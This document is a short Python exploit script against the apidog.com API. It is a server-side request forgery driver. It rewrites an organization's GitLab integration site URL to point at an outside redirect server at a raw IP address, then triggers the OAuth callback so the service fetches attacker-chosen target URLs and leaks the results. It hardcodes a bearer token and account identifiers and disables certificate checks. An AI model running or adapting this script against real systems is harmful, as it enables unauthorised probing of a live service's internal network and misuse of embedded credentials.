import json,ssl,urllib.request,urllib.error,urllib.parse,time,random,re,sys,html
BASE='https://api.eu.apidog.com'
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}),urllib.request.HTTPSHandler(context=CTX))
TOK='Bearer X-0SW01Zx1tgmJfHHjhsOr8fXbV1NmKo'; DEV='8213590c881627c48fbad494e5fa8d03'
UID=353057; OID=345686; TEAM=19777
REDIRECT_HUB='http://204.44.67.184:8000/redirect'

def req(path,method='GET',body=None,timeout=40,hdr=None):
    h={"Accept":"application/json","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Mode":"WEB","X-Client-Version":"2.8.57","Accept-Language":"en-US","Authorization":TOK}
    if hdr:
        for k,v in hdr.items(): h[k]=v
    data=None
    if body is not None: data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=data,headers=h,method=method)
    try:
        with OP.open(r,timeout=timeout) as x: return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)

def set_siteurl(url):
    s,b=req('/api/v1/organizations/%d/gitlab-setting'%OID,'PUT',body={"siteUrl":url,"clientId":"testcid","clientSecret":"testsec"})
    return s,b[:300]

def ssrf_once(target_url,timeout=90):
    # siteUrl points to REDIRECT_HUB?to=<target_url>?  ; append ? so callback /oauth/token lands in query
    su=REDIRECT_HUB+"?to="+urllib.parse.quote(target_url.rstrip('?')+'?',safe='')
    set_siteurl(su)
    nonce=str(int(time.time()*1000))+str(random.randint(0,9999))
    state="0_gitlab_%d_0_organization_%d_%s_AutoImport"%(UID,TEAM,nonce)
    path="/api/v1/projects/git-connections/gitlab-callback?"+urllib.parse.urlencode({"code":"C","state":state})
    h={"Accept":"text/html","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Version":"2.8.57","Authorization":TOK}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    t=time.time()
    try:
        with OP.open(r,timeout=timeout) as x: s=x.status; b=x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: s=e.code; b=e.read().decode('utf-8','replace')
    except Exception as e: s=-1; b=repr(e)
    dt=round(time.time()-t,1); bt=html.unescape(b)
    m=re.search(r'[?&]error=([^&#"\s]*)',bt)
    err=urllib.parse.unquote(m.group(1)) if m else None
    return {"target":target_url,"http":s,"dt":dt,"error":err,"raw":(None if err is not None else bt[:1200])}

if __name__=="__main__":
    # usage: drive.py <target_url> [more...]
    for t in sys.argv[1:]:
        r=ssrf_once(t)
        print(json.dumps(r)[:1600],flush=True)
        time.sleep(0.4)
